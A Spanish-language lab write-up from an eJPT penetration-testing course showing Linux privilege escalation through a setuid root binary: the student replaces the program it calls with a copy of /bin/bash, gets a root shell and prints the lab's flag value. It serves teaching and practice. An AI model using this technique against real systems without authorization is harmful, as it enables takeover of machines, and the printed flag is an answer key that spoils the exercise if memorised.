---
title: "SUID"
aliases:
  - "Linux SUID Privilege Escalation"
  - "Exploiting Setuid Programs"
course: eJPT
module: "Host & Network Penetration Testing — Linux Attacks"
type: lab
tags:
  - ine/ejpt/linux
  - tipo/lab
lang: es
---

# 🔬 SUID

← [Inicio](../../../../README.md) / [eJPT](../../../README.md) / [Ataques basados en host](../../1-system-attack.md) / **SUID**

## Lab 1

> [!example] 🔬 [Exploiting Setuid Programs](https://www.attackdefense.com/challengedetails?cid=73)
> - Escalada de privilegios mediante **SUID**
> - Sesión ya iniciada como el usuario sin privilegios `student`

```bash
pwd
ls -al
```

```bash
drwxr-xr-x 1 student student 4096 Sep 22  2018 .
drwxr-xr-x 1 root    root    4096 Sep 22  2018 ..
-rw-r--r-- 1 root    root      88 Sep 22  2018 .bashrc
-r-x------ 1 root    root    8296 Sep 22  2018 greetings
-rwsr-xr-x 1 root    root    8344 Sep 22  2018 welcome
```

> [!note] Hallazgo
> El archivo `welcome` tiene aplicado el permiso `SUID`.

```bash
./greetings
	bash: ./greetings: Permission denied
./welcome
	Welcome to Attack Defense Labs
```

```bash
file welcome
```

```bash
welcome: setuid ELF 64-bit LSB shared object, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2,for GNU/Linux 3.2.0, BuildID[sha1]=199bc8fd6e66e29f770cdc90ece1b95484f34fca, not stripped
```

```bash
strings welcome
```

![Análisis del binario welcome](assets/image-20230319194050643.png)

- Invoca al binario `greetings`:

```bash
rm greetings
cp /bin/bash greetings
./welcome
```

![Explotación del binario greetings](assets/image-20230319194317860.png)

```bash
cd /root
cat flag
```

> [!success]- Revelar Flag 🚩
> `b92bcdc876d52108778e2d81f3b01494`
>
> ![Captura de la flag](assets/image-20230319194412904.png)

------
